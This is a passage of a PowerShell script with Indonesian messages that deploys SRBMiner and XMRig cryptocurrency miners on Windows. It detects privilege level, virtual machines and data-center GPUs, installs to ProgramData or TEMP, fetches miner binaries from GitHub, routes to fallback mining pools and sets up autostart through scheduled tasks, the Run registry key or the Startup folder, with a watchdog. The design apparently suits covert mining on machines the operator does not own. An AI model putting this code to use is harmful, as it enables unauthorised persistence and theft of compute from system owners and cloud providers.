    }
    if (-not (Test-UInt $Cfg.XmrDonate)) {
        Fail-Exit 'Nilai --xmr-donate harus berupa angka bulat >= 0.'
    }
}

function Init-RuntimePaths {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $pr = New-Object Security.Principal.WindowsPrincipal($id)
    $State.IsAdmin = $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $State.IsSystem = ($id.User.Value -eq 'S-1-5-18')
    $State.UserName = $id.Name
    $State.UserSid = $id.User.Value
    $safeUser = Sanitize-Id ($env:USERNAME)

    if ($State.IsSystem) {
        $State.Unprivileged = '0'
        $State.PrivLabel = 'SYSTEM (penuh)'
    } elseif ($State.IsAdmin) {
        $State.Unprivileged = '0'
        $State.PrivLabel = 'Administrator (penuh)'
    } else {
        $State.Unprivileged = '1'
        $State.PrivLabel = 'Standard User (non-admin)'
    }

    if ($State.Unprivileged -eq '0' -and $env:ProgramData -and (Test-DirWritable $env:ProgramData)) {
        $State.DataDir = Join-Path $env:ProgramData 'srbminer\state'
        $State.RuntimeDir = Join-Path $env:ProgramData 'srbminer\run'
    } elseif ($env:LOCALAPPDATA -and (Test-DirWritable $env:LOCALAPPDATA)) {
        $State.DataDir = Join-Path $env:LOCALAPPDATA 'srbminer\state'
        $State.RuntimeDir = Join-Path $env:TEMP ("miner_rt_" + $safeUser)
    } else {
        $State.DataDir = Join-Path $env:TEMP ("miner_state_" + $safeUser)
        $State.RuntimeDir = Join-Path $env:TEMP ("miner_rt_" + $safeUser)
    }

    $State.DataVolatile = if (Test-DirInTemp $State.DataDir) { '1' } else { '0' }

    if ([string]::IsNullOrEmpty($Cfg.Worker)) {
        $hn = if ($env:COMPUTERNAME) { $env:COMPUTERNAME } else { [Environment]::MachineName }
        $Cfg.Worker = Sanitize-Id (($hn -split '\.')[0])
    }
    $State.WorkerSafe = Sanitize-Id $Cfg.Worker
    $Cfg.Worker = $State.WorkerSafe

    if ($State.CustomLog -ne '1') { $Cfg.LogFile = Join-Path $State.DataDir ("srbminer_" + $State.WorkerSafe + ".log") }
    if ($State.CustomErr -ne '1') { $Cfg.ErrLog = Join-Path $State.DataDir ("srbminer_wd_" + $State.WorkerSafe + ".log") }
    $Cfg.PidFile = Join-Path $State.RuntimeDir ("srbminer_" + $State.WorkerSafe + ".pid")
    $State.WatchdogPidFile = Join-Path $State.RuntimeDir ("srbminer_wd_" + $State.WorkerSafe + ".pid")
    $State.WatchdogScript = Join-Path $State.DataDir ("srbminer_wd_" + $State.WorkerSafe + ".ps1")
    $State.ManifestFile = Join-Path $State.DataDir ("miner_manifest_" + $State.WorkerSafe + ".env")
}

function Refresh-InstallPaths {
    $State.MinerVerDash = $Cfg.MinerVer -replace '\.', '-'
    if (-not [string]::IsNullOrEmpty($Cfg.MinerUrl)) {
        $State.MinerUrlResolved = $Cfg.MinerUrl
    } else {
        $State.MinerUrlResolved = "https://github.com/doktor83/SRBMiner-Multi/releases/download/$($Cfg.MinerVer)/SRBMiner-Multi-$($State.MinerVerDash)-win64.zip"
    }
    $State.MinerArchive = Join-Path $State.InstallDir ("SRBMiner-Multi-" + $State.MinerVerDash + "-win64.zip")
    $State.MinerDir = Join-Path $State.InstallDir ("SRBMiner-Multi-" + $State.MinerVerDash)
    $State.MinerBin = Join-Path $State.MinerDir 'SRBMiner-MULTI.exe'

    if (-not [string]::IsNullOrEmpty($Cfg.XmrigUrl)) {
        $State.XmrigUrlResolved = $Cfg.XmrigUrl
    } else {
        $State.XmrigUrlResolved = "https://github.com/xmrig/xmrig/releases/download/v$($Cfg.XmrigVer)/xmrig-$($Cfg.XmrigVer)-msvc-win64.zip"
    }
    $State.XmrigArchive = Join-Path $State.InstallDir ("xmrig-" + $Cfg.XmrigVer + "-msvc-win64.zip")
    $State.XmrigDir = Join-Path $State.InstallDir ("xmrig-" + $Cfg.XmrigVer)
    $State.XmrigBin = Join-Path $State.XmrigDir 'xmrig.exe'

    $State.RunnerScript = Join-Path $State.InstallDir ("run_" + $State.WorkerSafe + ".cmd")
    $State.RunnerBgScript = Join-Path $State.InstallDir ("run_" + $State.WorkerSafe + "_bg.cmd")
    $State.BootScript = Join-Path $State.InstallDir ("boot_" + $State.WorkerSafe + ".ps1")
}

# [3] Autonomous Telemetry Sensor & GPU Classifier
function Get-VendorName {
    param([string]$Vid)
    switch ($Vid.ToLowerInvariant()) {
        '0x10de' { 'NVIDIA' }
        '0x1002' { 'AMD/ATI' }
        '0x8086' { 'Intel' }
        '0x1af4' { 'Virtio (Virtual)' }
        '0x1234' { 'QEMU/Bochs (Virtual)' }
        '0x1b36' { 'QXL (Virtual)' }
        '0x15ad' { 'VMware (Virtual)' }
        '0x1013' { 'Cirrus (Virtual)' }
        '0x80ee' { 'VirtualBox (Virtual)' }
        '0x1414' { 'Hyper-V (Virtual)' }
        '0x1a03' { 'ASPEED BMC' }
        '0x102b' { 'Matrox BMC' }
        '0x0000' { 'Microsoft/Virtual' }
        default  { "Unknown($Vid)" }
    }
}

function Get-GpuLineLabel {
    param([string]$Name)
    if ([string]::IsNullOrEmpty($Name)) { return '-' }
    if ($Name -imatch 'Tesla|A100|A800|A40|A30|A16|A10\b|H100|H200|H800|B100|B200|GB200|L40S?|L4\b|L2\b|T4\b|P100|P40|P4\b|V100|M60|M40|K80|Instinct|MI[0-9]{2,3}|Data Center GPU|Gaudi|Flex [0-9]') { return 'DataCenter/AI' }
    if ($Name -imatch 'Quadro|RTX PRO|RTX A[0-9]{4}|RTX [2-6]000 Ada|Radeon PRO|FirePro|Arc Pro') { return 'Workstation' }
    if ($Name -imatch 'Laptop GPU|Max-Q|Mobile|MX[0-9]{3}|(GeForce|RTX|GTX) [0-9]{3,4}M\b|RX [0-9]{3,4}[MS]\b|Radeon [0-9]{3}M\b') { return 'Mobile/Laptop' }
    if ($Name -imatch 'GeForce|RTX|GTX|Radeon RX|Radeon VII|Intel Arc|Arc [AB][0-9]{3}') { return 'Gaming/Consumer' }
    return '-'
}

function Mark-VendorBasic {
    param([string]$Vid)
    switch ($Vid.ToLowerInvariant()) {
        '0x10de' { $State.HasNvidiaPci = '1' }
        '0x1002' { $State.HasAmdPci = '1' }
        '0x8086' { $State.HasIntelPci = '1' }
        '0x1af4' { $State.HasVirtualGpu = '1' }
        '0x1234' { $State.HasVirtualGpu = '1' }
        '0x1b36' { $State.HasVirtualGpu = '1' }
        '0x15ad' { $State.HasVirtualGpu = '1' }
        '0x1013' { $State.HasVirtualGpu = '1' }
        '0x80ee' { $State.HasVirtualGpu = '1' }
        '0x1414' { $State.HasVirtualGpu = '1' }
        '0x0000' { $State.HasVirtualGpu = '1' }
        '0x1a03' { $State.HasBmcDisplay = '1' }
        '0x102b' { $State.HasBmcDisplay = '1' }
    }
}

function Auto-SenseSystem {
    Load-NativeHelpers
    $pa = if ($env:PROCESSOR_ARCHITEW6432) { $env:PROCESSOR_ARCHITEW6432 } else { $env:PROCESSOR_ARCHITECTURE }
    switch ($pa.ToUpperInvariant()) {
        'AMD64' { $State.Arch = 'x86_64' }
        'X64'   { $State.Arch = 'x86_64' }
        'ARM64' { $State.Arch = 'aarch64' }
        'X86'   { $State.Arch = 'x86' }
        default { $State.Arch = $pa }
    }

    $osList = Get-CimOrWmi 'Win32_OperatingSystem'
    if ($osList.Count -gt 0) {
        $os = $osList[0]
        $State.OsName = [string]$os.Caption
        $State.OsVersion = [string]$os.Version
        $State.OsBuild = [string]$os.BuildNumber
        $State.MemTotalKb = [int64]$os.TotalVisibleMemorySize
        $State.MemAvailKb = [int64]$os.FreePhysicalMemory
        $State.MemUsedKb = [Math]::Max(0, ($State.MemTotalKb - $State.MemAvailKb))
        $State.MemPct = if ($State.MemTotalKb -gt 0) { [int](($State.MemUsedKb * 100) / $State.MemTotalKb) } else { 0 }
        $State.MemTotalMb = [int]($State.MemTotalKb / 1024)
        $State.MemAvailMb = [int]($State.MemAvailKb / 1024)
        $virtTot = [int64]$os.TotalVirtualMemorySize
        $virtFree = [int64]$os.FreeVirtualMemory
        $State.SwapTotalKb = [Math]::Max(0, ($virtTot - $State.MemTotalKb))
        $State.SwapFreeKb = [Math]::Max(0, ($virtFree - $State.MemAvailKb))
        try {
            $boot = $os.LastBootUpTime
            if ($boot -is [string]) {
                $boot = [System.Management.ManagementDateTimeConverter]::ToDateTime($boot)
            }
            $up = (Get-Date) - $boot
            if ($up.Days -gt 0) { $State.UptimeStr = ('{0}d {1}h {2}m' -f $up.Days, $up.Hours, $up.Minutes) }
            elseif ($up.Hours -gt 0) { $State.UptimeStr = ('{0}h {1}m' -f $up.Hours, $up.Minutes) }
            else { $State.UptimeStr = ('{0}m' -f $up.Minutes) }
        } catch {}
    }

    $csList = Get-CimOrWmi 'Win32_ComputerSystem'
    $biosList = Get-CimOrWmi 'Win32_BIOS'
    $mfg = if ($csList.Count -gt 0) { [string]$csList[0].Manufacturer } else { '' }
    $mdl = if ($csList.Count -gt 0) { [string]$csList[0].Model } else { '' }
    $biosVer = if ($biosList.Count -gt 0) { [string]$biosList[0].SMBIOSBIOSVersion } else { '' }
    $biosMfg = if ($biosList.Count -gt 0) { [string]$biosList[0].Manufacturer } else { '' }
    $probeStr = "$mfg $mdl $biosVer $biosMfg"
    if ($probeStr -imatch 'Virtual|QEMU|KVM|VMware|Bochs|Xen|i440FX|Q35|Standard PC|SeaBIOS|Parallels|HVM|OpenStack|Innotek|VirtualBox') {
        $State.EnvIsVirt = '1'
        $State.EnvType = "VM [$mdl]"
    } else {
        $State.EnvIsVirt = '0'
        $State.EnvType = if ($mdl) { "Bare-metal [$mdl]" } else { 'Bare-metal' }
    }

    $cpus = Get-CimOrWmi 'Win32_Processor'
    if ($cpus.Count -gt 0) {
        $State.CpuModel = ([string]$cpus[0].Name).Trim()
        $totCores = 0; $totLogical = 0; $totL3 = 0
        foreach ($c in $cpus) {
            if ($c.NumberOfCores) { $totCores += [int]$c.NumberOfCores }
            if ($c.NumberOfLogicalProcessors) { $totLogical += [int]$c.NumberOfLogicalProcessors }
            if ($c.L3CacheSize) { $totL3 += [int]$c.L3CacheSize }
        }
        $State.CpuCores = if ($totCores -gt 0) { $totCores } else { [Environment]::ProcessorCount }
        $State.CpuLogical = if ($totLogical -gt 0) { $totLogical } else { [Environment]::ProcessorCount }
        $State.CpuL3Mb = [Math]::Round($totL3 / 1024.0, 1)
    } else {
        $State.CpuLogical = [Environment]::ProcessorCount
        $State.CpuCores = [Environment]::ProcessorCount
    }

    $flOut = New-Object System.Collections.Generic.List[string]
    if ($script:NativeLoaded) {
        $featMap = @(
            @{ Id = 37; Name = 'sse4.1' },
            @{ Id = 38; Name = 'sse4.2' },
            @{ Id = 39; Name = 'avx' },
            @{ Id = 40; Name = 'avx2' },
            @{ Id = 41; Name = 'avx512f' }
        )
        foreach ($ft in $featMap) {
            try {
                if ([MinerNative]::IsProcessorFeaturePresent([uint32]$ft.Id)) {
                    [void]$flOut.Add($ft.Name)
                }
            } catch {}
        }
        try {
            $State.HugepagesPriv = if ([MinerNative]::HasLockMemoryPrivilege()) { 'granted' } else { 'missing' }
        } catch {
            $State.HugepagesPriv = 'unknown'
        }
    }
    $State.CpuFlags = if ($flOut.Count -gt 0) { ($flOut -join ' ') } else { 'probe-via-miner' }

    # Runtime libraries check
    $sys32 = Join-Path $env:SystemRoot 'System32'
    $libs = New-Object System.Collections.Generic.List[string]
    foreach ($pair in @(
        @{ Label = 'CUDA';   File = 'nvcuda.dll' },
        @{ Label = 'OpenCL'; File = 'OpenCL.dll' },
        @{ Label = 'AMDOCL'; File = 'amdocl64.dll' },
        @{ Label = 'VCRun';  File = 'vcruntime140.dll' }
    )) {
        $hit = Test-Path -LiteralPath (Join-Path $sys32 $pair.File)
        [void]$libs.Add("$($pair.Label)=" + $(if ($hit) { 'OK' } else { 'NO' }))
    }
    $State.RuntimeLibs = ($libs -join ' | ')
}

function Auto-SenseDisk {
    $State.DiskReport.Clear()
    try {
        foreach ($di in [System.IO.DriveInfo]::GetDrives()) {
            if (-not $di.IsReady) { continue }
            if ($di.DriveType -notin @('Fixed', 'Ram')) { continue }
            $totKb = [double]$di.TotalSize / 1024.0
            $avlKb = [double]$di.AvailableFreeSpace / 1024.0
            $usdKb = [Math]::Max(0, $totKb - $avlKb)
            $pct = if ($totKb -gt 0) { [int](($usdKb * 100) / $totKb) } else { 0 }
            $row = ('{0,-5} {1,9} tot | {2,9} used | {3,9} free ({4,3}%) | {5,-6} {6}' -f `
                $di.Name, (Format-Kb $totKb), (Format-Kb $usdKb), (Format-Kb $avlKb), $pct, $di.DriveFormat, $di.DriveType)
            [void]$State.DiskReport.Add($row)
        }
    } catch {}
}

function Get-RegistryDisplayVramMap {
    $map = @{}
    $baseKey = 'HKLM:\SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}'
    if (-not (Test-Path $baseKey)) { return $map }
    Get-ChildItem -Path $baseKey -ErrorAction SilentlyContinue | Where-Object { $_.PSChildName -match '^\d{4}$' } | ForEach-Object {
        try {
            $props = Get-ItemProperty -Path $_.PSPath -ErrorAction SilentlyContinue
            if (-not $props) { return }
            $mid = [string]$props.MatchingDeviceId
            $qw = $props.'HardwareInformation.qwMemorySize'
            if ($mid -and $null -ne $qw) {
                $bytes = 0L
                if ($qw -is [byte[]]) {
                    if ($qw.Length -ge 8) { $bytes = [BitConverter]::ToInt64($qw, 0) }
                    elseif ($qw.Length -ge 4) { $bytes = [BitConverter]::ToUInt32($qw, 0) }
                } else {
                    $bytes = [int64]$qw
                }
                if ($bytes -gt 0) {
                    $map[$mid.ToLowerInvariant()] = [int][Math]::Floor($bytes / 1048576.0)
                }
            }
        } catch {}
    }
    return $map
}

function Auto-SenseGpu {
    $State.HasNvidiaPci = '0'; $State.HasAmdPci = '0'; $State.HasAmdDgpu = '0'; $State.HasAmdIgpu = '0'
    $State.HasIntelPci = '0'; $State.HasIntelDgpu = '0'; $State.HasIntelIgpu = '0'
    $State.HasVirtualGpu = '0'; $State.HasBmcDisplay = '0'; $State.HasVgpuNvidia = '0'
    $State.PciGpuCount = 0; $State.PciGpuLines.Clear()
    $State.NvidiaSmiPath = ''; $State.NvidiaSmiGpus = 0; $State.NvidiaDetail.Clear()
    $State.NvidiaVirtMode = ''; $State.NvidiaMigInfo = ''
    $sumParts = New-Object System.Collections.Generic.List[string]

    $regVram = Get-RegistryDisplayVramMap
    $vcs = Get-CimOrWmi 'Win32_VideoController'
    $basicDisplayRegex = 'Basic Display|Microsoft Basic|\u57fa\u672c\u663e\u793a|Standard VGA|QXL|VMware|Cirrus|Virtio|VirtualBox|Bochs|ASPEED|Matrox'

    foreach ($vc in $vcs) {
        $State.PciGpuCount++
        $name = ([string]$vc.Name).Trim()
        $pnp = [string]$vc.PNPDeviceID
        $drvVer = if ($vc.DriverVersion) { [string]$vc.DriverVersion } else { '-' }
        $vid = '0x0000'; $did = '0x0000'
        if ($pnp -imatch 'VEN_([0-9A-Fa-f]{4}).*DEV_([0-9A-Fa-f]{4})') {
            $vid = '0x' + $matches[1].ToLowerInvariant()
            $did = '0x' + $matches[2].ToLowerInvariant()
        }

        $vramMb = 0
        if ($pnp) {
            $pnpLower = $pnp.ToLowerInvariant()
            foreach ($k in $regVram.Keys) {
                if ($pnpLower.StartsWith($k)) { $vramMb = [int]$regVram[$k]; break }
            }
        }
        if ($vramMb -eq 0 -and $vc.AdapterRAM -and [uint64]$vc.AdapterRAM -gt 0) {
            $vramMb = [int][Math]::Floor([uint64]$vc.AdapterRAM / 1048576.0)
        }

        $vn = Get-VendorName $vid
        Mark-VendorBasic $vid
        $line = Get-GpuLineLabel $name
        $type = 'Unknown'

        if ($pnp -imatch '^ROOT\\BASICDISPLAY' -or ($vid -eq '0x0000' -and $name -imatch $basicDisplayRegex)) {
            $type = 'Virtual Display'
            $State.HasVirtualGpu = '1'
        } else {
            switch ($vid) {
                '0x10de' {
                    $type = if ($State.EnvIsVirt -eq '1') { 'dGPU/Cloud-Passthrough' } else { 'dGPU' }
                }
                '0x1002' {
                    if ($name -imatch 'Instinct|MI[0-9]{2,3}|Radeon PRO|FirePro|Radeon RX|Radeon VII|Vega (56|64)|R9 |R7 |RX [0-9]{3,4}') {
                        $type = 'dGPU'; $State.HasAmdDgpu = '1'
                    } elseif ($name -imatch 'Renoir|Cezanne|Barcelo|Rembrandt|Phoenix|Hawk Point|Strix|Raphael|Granite Ridge|Picasso|Raven|Lucienne|Mendocino|Vega [0-9]{1,2}\b') {
                        $type = 'iGPU/APU'; $State.HasAmdIgpu = '1'
                    } elseif ($vramMb -ge 2048) {
                        $type = 'dGPU'; $State.HasAmdDgpu = '1'
                    } else {
                        $type = 'iGPU/APU'; $State.HasAmdIgpu = '1'
                    }
                    if ($State.EnvIsVirt -eq '1' -and $type -eq 'dGPU') { $type = 'dGPU/Cloud-Passthrough' }
                }
                '0x8086' {
                    if ($name -imatch '\bArc\b|\bDG[12]\b|Data Center GPU|Flex [0-9]' -or $did -imatch '^0x(569|56a|56b|56c|e20|e21)') {
                        $type = 'dGPU(Intel Arc)'; $State.HasIntelDgpu = '1'
                    } else {
                        $type = 'iGPU'; $State.HasIntelIgpu = '1'
                    }
                }
                '0x1af4' { $type = 'Virtual Display' }
                '0x1234' { $type = 'Virtual Display' }
                '0x1b36' { $type = 'Virtual Display' }
                '0x15ad' { $type = 'Virtual Display' }
                '0x1013' { $type = 'Virtual Display' }
                '0x80ee' { $type = 'Virtual Display' }
                '0x1414' { $type = 'Virtual Display' }
                '0x1a03' { $type = 'BMC Display' }
                '0x102b' { $type = 'BMC Display' }
                default {
                    if ($name -imatch $basicDisplayRegex) {
                        $type = 'Virtual Display'; $State.HasVirtualGpu = '1'
                    }
                }
            }
        }

        $extra = if ($vramMb -gt 0) { " | vram=${vramMb} MiB" } else { '' }
        [void]$sumParts.Add("${vn}[${type}](${vid}:${did})")
        [void]$State.PciGpuLines.Add("$name | $vn ($vid`:$did) | drv=$drvVer | tipe=$type | lini=$line$extra")
    }

    # Check nvidia-smi
    $smiCmd = Get-Command 'nvidia-smi.exe' -ErrorAction SilentlyContinue
    if ($smiCmd) {
        $State.NvidiaSmiPath = $smiCmd.Source
    } else {
        foreach ($cand in @(
            (Join-Path $env:SystemRoot 'System32\nvidia-smi.exe'),
            (Join-Path $env:ProgramFiles 'NVIDIA Corporation\NVSMI\nvidia-smi.exe')
        )) {
            if ($cand -and (Test-Path -LiteralPath $cand)) {
                $State.NvidiaSmiPath = $cand
                break
            }
        }
    }

    if ($State.NvidiaSmiPath) {
        $prevEa = $ErrorActionPreference
        $ErrorActionPreference = 'Continue'
        try {
            $nout = @(& $State.NvidiaSmiPath -L 2>$null)
            $gpuLines = @($nout | Where-Object { $_ -match '^GPU \d+:' })
            $State.NvidiaSmiGpus = $gpuLines.Count
            if ($State.NvidiaSmiGpus -gt 0) {
                $det = @(& $State.NvidiaSmiPath '--query-gpu=index,name,memory.total,driver_version,pci.bus_id' '--format=csv,noheader' 2>$null | Select-Object -First 8)
                foreach ($dl in $det) { [void]$State.NvidiaDetail.Add([string]$dl) }
                $mig = @(& $State.NvidiaSmiPath '--query-gpu=mig.mode.current' '--format=csv,noheader' 2>$null)
                $State.NvidiaMigInfo = ($mig -join ',')
                $nq = @(& $State.NvidiaSmiPath '-q' 2>$null)
                $vmodes = New-Object System.Collections.Generic.List[string]
                foreach ($line in $nq) {
                    if ($line -match '^\s*(Virtualization Mode|vGPU Software Licensed Product|Host VGPU Mode)\s*:\s*(.+?)\s*$') {
                        $v = $matches[2]
                        if ($v -and $v -notin @('N/A', 'None', '[N/A]')) {
                            [void]$vmodes.Add("$($matches[1])=$v")
                            if ($v -imatch 'vgpu') { $State.HasVgpuNvidia = '1' }
                        }
                    }
                }
                $State.NvidiaVirtMode = ($vmodes | Select-Object -First 4) -join ';'
                $nnames = (@(& $State.NvidiaSmiPath '--query-gpu=name' '--format=csv,noheader' 2>$null | Select-Object -First 2) -join ',')
                $ntag = if ($State.HasVgpuNvidia -eq '1') { ' [vGPU]' } elseif ($State.EnvIsVirt -eq '1') { ' [Cloud/Passthrough]' } else { '' }
                $nline = Get-GpuLineLabel $nnames
                $State.GpuSummary = "NVIDIA x$($State.NvidiaSmiGpus)$ntag ($nnames) [$nline]"
                return
            }
        } catch {} finally { $ErrorActionPreference = $prevEa }
    }

    if ($sumParts.Count -gt 0) {
        $State.GpuSummary = ($sumParts -join ', ')
    } else {
        $State.GpuSummary = 'tidak terdeteksi (CPU-only)'
    }
}

function Auto-SenseNetAndTools {
    $ips = New-Object System.Collections.Generic.List[string]
    $dns = New-Object System.Collections.Generic.List[string]
    try {
        foreach ($ni in [System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces()) {
            if ($ni.OperationalStatus -ne 'Up') { continue }
            if ($ni.NetworkInterfaceType -eq 'Loopback') { continue }
            $ipProps = $ni.GetIPProperties()
            foreach ($ua in $ipProps.UnicastAddresses) {
                if ($ua.Address.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) {
                    $s = $ua.Address.ToString()
                    if (-not $s.StartsWith('127.') -and -not $s.StartsWith('169.254.')) {
                        if (-not $ips.Contains($s)) { [void]$ips.Add($s) }
                    }
                }
            }
            foreach ($da in $ipProps.DnsAddresses) {
                if ($da.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) {
                    $d = $da.ToString()
                    if (-not $dns.Contains($d) -and $dns.Count -lt 3) { [void]$dns.Add($d) }
                }
            }
        }
    } catch {}
    $State.LocalIp = if ($ips.Count -gt 0) { ($ips -join ' ') } else { '-' }
    $State.DnsServers = if ($dns.Count -gt 0) { ($dns -join ' ') } else { '-' }

    $av = New-Object System.Collections.Generic.List[string]
    $ms = New-Object System.Collections.Generic.List[string]
    foreach ($t in @('curl.exe', 'schtasks.exe', 'tasklist.exe', 'taskkill.exe', 'wmic.exe', 'secedit.exe', 'nvidia-smi.exe', 'findstr.exe')) {
        if (Get-Command $t -ErrorAction SilentlyContinue) { [void]$av.Add($t) } else { [void]$ms.Add($t) }
    }
    $State.ToolsAvail = if ($av.Count -gt 0) { ($av -join ' ') } else { 'none' }
    $State.ToolsMiss = if ($ms.Count -gt 0) { ($ms -join ' ') } else { 'none' }
}

function Auto-ChooseInstallDir {
    if ($Cfg.InstallDir -ne 'auto') {
        $State.InstallDir = $Cfg.InstallDir
        $mb = Get-DirAvailMb $State.InstallDir
        if (Test-DirInTemp $State.InstallDir) {
            $State.InstallVolatile = '1'
            $State.InstallSource = "cli/env (TEMP, $mb MiB bebas)"
        } else {
            $State.InstallVolatile = '0'
            $State.InstallSource = "cli/env (persisten, $mb MiB bebas)"
        }
        Refresh-InstallPaths
        return
    }

    $cands = New-Object System.Collections.Generic.List[string]
    if ($State.Unprivileged -eq '0') {
        if ($env:ProgramData) { [void]$cands.Add((Join-Path $env:ProgramData 'srbminer')) }
        if ($env:SystemDrive) { [void]$cands.Add((Join-Path ($env:SystemDrive + '\') 'srbminer')) }
    }
    if ($env:LOCALAPPDATA) { [void]$cands.Add((Join-Path $env:LOCALAPPDATA 'srbminer')) }
    [void]$cands.Add((Join-Path $env:TEMP ("srbminer_" + (Sanitize-Id $env:USERNAME))))

    $firstVol = ''; $firstVolMb = 0
    foreach ($cand in $cands) {
        $mb = Get-DirAvailMb $cand
        if ($mb -lt 250) { continue }
        $ok = if ($Cfg.Action -eq 'run') { Test-DirExecWrite $cand } else { Test-DirWritable $cand }
        if (-not $ok) { continue }
        if (Test-DirInTemp $cand) {
            if (-not $firstVol) { $firstVol = $cand; $firstVolMb = $mb }
            continue
        }
        $State.InstallDir = $cand
        $State.InstallVolatile = '0'
        $State.InstallSource = "auto (persisten, exec OK, $mb MiB bebas)"
        Refresh-InstallPaths
        return
    }

    if ($firstVol) {
        $State.InstallDir = $firstVol
        $State.InstallVolatile = '1'
        $State.InstallSource = "auto (TEMP, exec OK, $firstVolMb MiB bebas)"
    } else {
        $State.InstallDir = Join-Path $State.RuntimeDir 'srbminer'
        $State.InstallVolatile = if (Test-DirInTemp $State.InstallDir) { '1' } else { '0' }
        $State.InstallSource = 'fallback'
    }
    Refresh-InstallPaths
}

function Test-TcpReachable {
    param([string]$Endpoint)
    $hp = $Endpoint -replace '^(stratum\+tcp://|stratum\+ssl://|ssl://)', ''
    $idx = $hp.LastIndexOf(':')
    if ($idx -le 0) { return 2 }
    $hostName = $hp.Substring(0, $idx)
    $portStr = $hp.Substring($idx + 1)
    if (-not (Test-UInt $portStr)) { return 2 }
    $port = [int]$portStr
    $client = New-Object System.Net.Sockets.TcpClient
    try {
        $ar = $client.BeginConnect($hostName, $port, $null, $null)
        if ($ar.AsyncWaitHandle.WaitOne(3000, $false)) {
            $client.EndConnect($ar)
            return 0
        }
        return 1
    } catch {
        return 1
    } finally {
        $client.Close()
    }
}

function Test-TlsPortAuto {
    param([string]$Endpoint)
    return ($Endpoint -match ':(443|2443|3334|10128|9000)$')
}

function Auto-DecidePool {
    if ($State.ActiveEngine -eq 'cpu') {
        $State.SelectedPool = $Cfg.XmrPool
        switch ($Cfg.XmrTls) {
            '1'    { $State.XmrTlsResolved = '1' }
            '0'    { $State.XmrTlsResolved = '0' }
            'auto' { $State.XmrTlsResolved = if (Test-TlsPortAuto $Cfg.XmrPool) { '1' } else { '0' } }
        }
        $rc = Test-TcpReachable $Cfg.XmrPool
        if ($rc -eq 0) {
            $State.PoolStatus = 'REACHABLE via TcpClient'
            return
        }
        $State.PoolStatus = 'UNREACHABLE via TcpClient'
        if ($Cfg.XmrBackupPool -and $Cfg.AutoRoute -eq '1') {
            if ((Test-TcpReachable $Cfg.XmrBackupPool) -eq 0) {
                Log-Warn "Pool XMR utama ($($Cfg.XmrPool)) tak terjangkau; beralih ke backup ($($Cfg.XmrBackupPool))."
                $State.SelectedPool = $Cfg.XmrBackupPool
                $State.PoolStatus = "FALLBACK REACHABLE (dari $($Cfg.XmrPool))"
                if ($Cfg.XmrTls -eq 'auto') {
                    $State.XmrTlsResolved = if (Test-TlsPortAuto $Cfg.XmrBackupPool) { '1' } else { '0' }
                }
            }
        }
        return
    }

    $State.SelectedPool = $Cfg.Pool
    if ((Test-TcpReachable $Cfg.Pool) -eq 0) {
        $State.PoolStatus = 'REACHABLE via TcpClient'
        return
    }
    $State.PoolStatus = 'UNREACHABLE via TcpClient'
    if ($Cfg.AutoRoute -ne '1') { return }

    $fbList = New-Object System.Collections.Generic.List[string]
    if ($Cfg.BackupPool) { [void]$fbList.Add($Cfg.BackupPool) }
    if ($Cfg.Pool -match 'luckypool\.io:') {
        [void]$fbList.Add(($Cfg.Pool -replace 'luckypool\.io', 'lproute.com'))
    }
    foreach ($fb in $fbList) {
        if ((Test-TcpReachable $fb) -eq 0) {
            Log-Warn "Pool utama ($($Cfg.Pool)) tak terjangkau; beralih ke fallback ($fb)."
            $State.SelectedPool = $fb
            $State.PoolStatus = "FALLBACK REACHABLE (dari $($Cfg.Pool))"
            return
        }
    }
}

# [3b] Autostart Backend Detection
function Auto-DecideAutostart {
    $State.AutostartMethod = 'none'
    $State.AutostartNote = ''

    if ($Cfg.Foreground -eq '1' -or $Cfg.Autostart -eq '0' -or $Cfg.AutostartMethod -eq 'none') {
        $Cfg.Autostart = '0'
        $State.AutostartMethod = 'none'
        return
    }

    $hasSchtasks = [bool](Get-Command 'schtasks.exe' -ErrorAction SilentlyContinue)
    if ($Cfg.AutostartMethod -ne 'auto') {
        switch ($Cfg.AutostartMethod) {
            'schtasks' {
                if ($hasSchtasks) {
                    $State.AutostartMethod = 'schtasks'
                    if ($State.Unprivileged -eq '1') {
                        $State.AutostartNote = 'non-admin: task berjalan saat user logon (bukan system boot).'
                    }
                } else {
                    $State.AutostartNote = 'schtasks.exe tidak ditemukan.'
                }
            }
            'registry' {
                $State.AutostartMethod = 'registry'
                $State.AutostartNote = 'HKCU Run berjalan saat user logon.'
            }
            'startup' {
                if ($env:APPDATA) {
                    $State.AutostartMethod = 'startup'
                    $State.AutostartNote = 'Startup folder berjalan saat user logon.'
                } else {
                    $State.AutostartNote = 'APPDATA tidak tersedia.'
                }
            }
        }
        $Cfg.Autostart = if ($State.AutostartMethod -ne 'none') { '1' } else { '0' }
        return
    }

    if ($hasSchtasks) {
        $State.AutostartMethod = 'schtasks'
        if ($State.Unprivileged -eq '1') {
            $State.AutostartNote = 'non-admin: task akan dijalankan saat user logon (ONLOGON).'
        }
    } else {
        $State.AutostartMethod = 'registry'
        $State.AutostartNote = 'schtasks tidak tersedia; fallback ke HKCU Run (ONLOGON).'
    }
    $Cfg.Autostart = '1'
}

function Auto-DecideExecutionPlan {
    Auto-SenseSystem
    Auto-SenseDisk
    Auto-SenseGpu
    Auto-SenseNetAndTools

    $State.GpuCompatible = '1'
    $State.CpuCompatible = '1'
    $State.Compatible = '1'
    $State.ActiveEngine = 'gpu'
    $State.FallbackReason = ''
    $State.IncompatReasons.Clear()
    $State.WarnNotes.Clear()

    $sys32 = Join-Path $env:SystemRoot 'System32'
    $hasCuda = Test-Path -LiteralPath (Join-Path $sys32 'nvcuda.dll')
    $hasOcl = (Test-Path -LiteralPath (Join-Path $sys32 'OpenCL.dll')) -or (Test-Path -LiteralPath (Join-Path $sys32 'amdocl64.dll'))

    if ($State.Arch -ne 'x86_64') {
        $State.CpuCompatible = '0'
        $State.GpuCompatible = '0'
        Add-Blocker "Arsitektur $($State.Arch) tidak didukung (binary Windows rilis resmi hanya x86_64)."
    }

    if ($State.NvidiaSmiGpus -gt 1) {
        $State.TopologyId = 'T1'
        $State.TopologyDesc = "Multi-GPU NVIDIA ($($State.NvidiaSmiGpus) unit siap)"
